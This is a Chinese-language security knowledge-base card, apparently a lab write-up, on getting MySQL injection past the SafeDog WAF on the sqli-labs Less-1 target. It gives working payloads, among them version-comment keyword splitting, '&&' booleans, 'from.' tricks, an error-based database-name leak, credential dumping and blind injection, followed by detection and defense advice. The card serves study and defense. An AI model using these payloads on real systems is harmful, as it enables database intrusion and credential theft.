---
id: web-generic-sqli-safedog-version-comment-filler-from-dot-bypass
title: 安全狗 WAF 字面量过滤下的 MySQL 注入绕过：&&/True 布尔、/*!60000…*/ 填充版本注释拆 order by 与 union select、from. 与 hex()/benchmark() 盲注
type: scenario
domain: web
path: web/generic/sqli
technique: safedog-literal-filter-version-comment-filler-from-dot-bypass
tags:
- sqli
- mysql
- waf-bypass
- safedog
- inline-comment
- version-comment
- blind
- hex
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1202
  verified_at: '2026-12-14T01:32:38+08:00'
  notes: 已对照原文全文及全部17张截图核对：and 1=1 拦截页、%26%26 True/False 布尔差异、order/*!60000ghtwf01*/by、union/*!60000ghtwf01*/select、database/**/() 出 security、-ghtwf01() 报错 FUNCTION security.ghtwf01 does not exist、schema_name/table_name/column_name 内联注释枚举、from. users 拖库、hex/benchmark 盲注均一致；版本注释号高于目标版本使内容不执行仅作分隔符的表述与截图及 MySQL 语义相符；affected_versions 未填正确（原文无版本区间）；与既有安全狗卡对比核心原语不同，非同链；未验证点为未独立复跑
url: /docs/web/generic/sqli/web-generic-sqli-safedog-version-comment-filler-from-dot-bypass/
draft: false
kb_aliases:
- 安全狗 SQL 注入绕过
- order/*!60000*/by
- union/*!60000*/select
- 版本注释填充绕过
- database/**/()
- from. 绕过
- benchmark 替代 sleep
- sqli-labs Less-1 安全狗
---

## 一句话结论

安全狗按 `and 1=1`、`order by`、`union select`、`database(`、`schema_name`/`table_name`/`column_name`、`sleep()`、`ascii()` 等字面量拦截时，在 sqli-labs Less-1 上可用 `&&`（`%26%26`）+ `True`/`False` 替代布尔条件；用 `order/*!60000ghtwf01*/by`、`union/*!60000ghtwf01*/select` 把关键字拆开（版本注释号高于目标 MySQL 版本使其内容不执行，WAF 失配而 MySQL 拼回关键字）；配合 `database/**/()`、`-不存在的函数()` 取库名、`/*!schema_name*/` 等包裹 information_schema 列名、`from.` 绕过 select+from 组合，盲注侧用 `hex(substr(...))` 替代 `ascii()`、库/表名用 `0x` 十六进制、`benchmark()` 替代 `sleep()`，即可完成完整拖库。

## 原理

- **版本注释填充拆关键字（本文核心）**：MySQL 的 `/*!NNNNN content*/` 是版本注释——服务器版本 ≥ NNNNN 时执行 content，否则整体视为注释。`order/*!60000ghtwf01*/by` 中版本号 60000（6.0.0）高于原文目标的 MySQL 5.x，注释内容 `ghtwf01` 不执行，MySQL 词法上只剩 `order` 与 `by` 两个关键字（注释充当分隔符），语义仍为 `order by`；而 WAF 的 `order\s+by` 正则因注释插入而失配。原文实测版本号必须大于 50000，否则注释内容会被执行成 `order ghtwf01 by` 而报错；若目标为 MySQL 8.0，需要选更大的版本号（如 90000）。`union/*!60000ghtwf01*/select` 同理。
- **布尔条件替代**：`and 1=1`/`and 1=2` 被拦时，用 URL 编码的 `&&`（`%26%26`）连接 MySQL 布尔字面量 `True`/`False`（TRUE=1、FALSE=0），语义等价且不命中 `and 1=1` 规则。
- **函数名与括号拆分**：`database/**/()` 用注释隔开函数名与 `(`，绕过 `database\(` 一类正则，MySQL 忽略注释照常调用。
- **报错带库名**：`-ghtwf01()` 对不存在的函数做减法，MySQL 报 `FUNCTION <当前库>.ghtwf01 does not exist`，错误信息直接泄露当前数据库名（原文得到 security）。
- **information_schema 列名内联注释**：`group_concat(/*!schema_name*/)`、`/*!table_name*/`、`/*!column_name*/` 用无版本号的可执行注释（总是执行）包裹被拦标识符，WAF 当注释跳过，MySQL 执行标识符。
- **select+from 组合绕过**：WAF 拦截 `select ... from` 组合时，写成 `select ... from. users`——点号打断正则匹配，MySQL 仍按 `from` 处理并查询 users 表（原文实测生效）。
- **盲注侧替代**：`ascii()` 被过滤时用 `hex(substr(...))=69` 比较十六进制值；库名/表名用 `0x...` 十六进制避免引号触发规则；`sleep()` 被过滤时用 `benchmark()` 制造时间差。

## 触发条件

- 目标为 MySQL/MariaDB 注入点，WAF 为安全狗（原文未标注具体版本）且按上述字面量做正则拦截。
- 原文环境：sqli-labs Less-1（字符型注入、结果可回显），PHPStudy + MySQL 5.x。
- 联合查询列数已知（原文 3 列）；盲注需要可观测的布尔差异或时间差。
- 版本注释填充号需高于目标 MySQL 版本（原文 5.x 用 60000；8.x 需更大）。

## 利用步骤

1. 基线：`?id=1' and 1=1--+` 与 `and 1=2` 被安全狗拦截（返回防火墙页面）。
2. 布尔替代：`?id=1' %26%26 True--+` 返回正常行、`%26%26 False--+` 返回空，建立 oracle。
3. 列数：`?id=1' order/*!60000ghtwf01*/by 2 --+` 逐列递增判断（原文 3 列）。
4. 回显位：`?id=0' union/*!60000ghtwf01*/select 1,2,3--+`，确认 2、3 位回显。
5. 取库名：`database/**/()` 内联注释拆分；或 `-ghtwf01()` 触发报错直接泄露库名。
6. 枚举：`group_concat(/*!schema_name*/) from information_schema.schemata`、`/*!table_name*/ ... where table_schema='security'`、`/*!column_name*/ ... && table_name=0x7573657273`（库/表名可用十六进制避免引号）。
7. 取数据：`group_concat(username,0x7e,password,0x7e) from. users`（`from.` 绕过组合检测），原文拖出全部账号口令。
8. 盲注：`%26%26 length(database/**/())=8` 判长；`%26%26 (hex(substr((select concat(/*!schema_name*/) from information_schema.schemata limit 0,1),1,1))=69)` 逐位；表名/列名同理；时间盲注把 `sleep()` 换成 `benchmark()`。

## PoC

```text
# 布尔替代
/index.php?id=1' %26%26 True--+
/index.php?id=1' %26%26 False--+

# 版本注释填充拆关键字
/index.php?id=1' order/*!60000ghtwf01*/by 2 --+
/index.php?id=0' union/*!60000ghtwf01*/select 1,2,3--+

# 取库名
/index.php?id=0' union/*!60000ghtwf01*/select 1,(database/**/()),3--+
/index.php?id=1'-ghtwf01()--+          # 报错: FUNCTION security.ghtwf01 does not exist

# 枚举与拖库
/index.php?id=0' union/*!60000ghtwf01*/select 1,(select group_concat(/*!schema_name*/) from information_schema.schemata),3--+
/index.php?id=0' union/*!60000ghtwf01*/select 1,(select group_concat(/*!table_name*/) from information_schema.tables where table_schema='security'),3--+
/index.php?id=0' union/*!60000ghtwf01*/select 1,(select group_concat(/*!column_name*/) from information_schema.columns where table_schema='security' %26%26 table_name=0x7573657273),3--+
/index.php?id=0' union/*!60000ghtwf01*/select 1,(select group_concat(username,0x7e,password,0x7e) from. users),3--+

# 盲注
/index.php?id=1' %26%26 length(database/**/())=8--+
/index.php?id=1' %26%26 (hex(substr((select concat(/*!schema_name*/) from information_schema.schemata limit 0,1),1,1))=69) --+
/index.php?id=1' %26%26 (hex(substr((select username from. users limit 0,1),1,1))=74) --+
# 时间盲注: sleep() 被过滤时用 benchmark()
```

## 变体与关联

- 关联：[[web-generic-sqli-safedog-ord-boolean-user-variable-function-bypass]]——同一安全狗环境下的另一组原语（ord(0x1) 布尔、@s:= 变量承接函数、`/*!union*/` 载体），与本卡部分重叠但布尔/联合载体不同。
- 关联：[[web-generic-sqli-safedog-and-or-if-odd-special-char-bypass]]——安全狗 and/or+if 连续字面量过滤的奇数字符绕过，针对盲注条件层。
- 关联：[[web-generic-sqli-versioned-comment-newline-tamper-waf-bypass]]——版本注释 + 换行的 sqlmap tamper；该卡版本号需 ≤ 目标版本使注释内容执行，本卡方向相反：版本号高于目标使注释内容不执行、仅充当分隔符。
- 变体：版本注释填充号随目标 MySQL 版本调整（5.x 用 >50000，8.x 需 >80000）；填充串可为任意字母。
- 变体：`from.` 依赖 MySQL 解析容忍度，其他库/版本需实测；盲注的 hex()/benchmark() 替换可按被过滤函数灵活替换。

## 检测与防御

- 检测：请求中出现 `/*!数字` 版本注释包裹/拆分 SQL 关键字、`%26%26`+True/False、`from.`、`database/**/()`、`benchmark(` 等特征；同一参数短时间大量布尔/时间型请求。
- 防御：参数化查询/预编译从根源消除注入；WAF 规则对版本注释、注释内空白、`&&`、`from.` 等做归一化后再匹配；关闭不必要的 MySQL 错误回显（避免 `-func()` 报错泄露库名）；限制 `benchmark` 等耗时函数。
- 加固：数据库最小权限、错误信息脱敏；对 WAF 规则做对抗性回归测试。
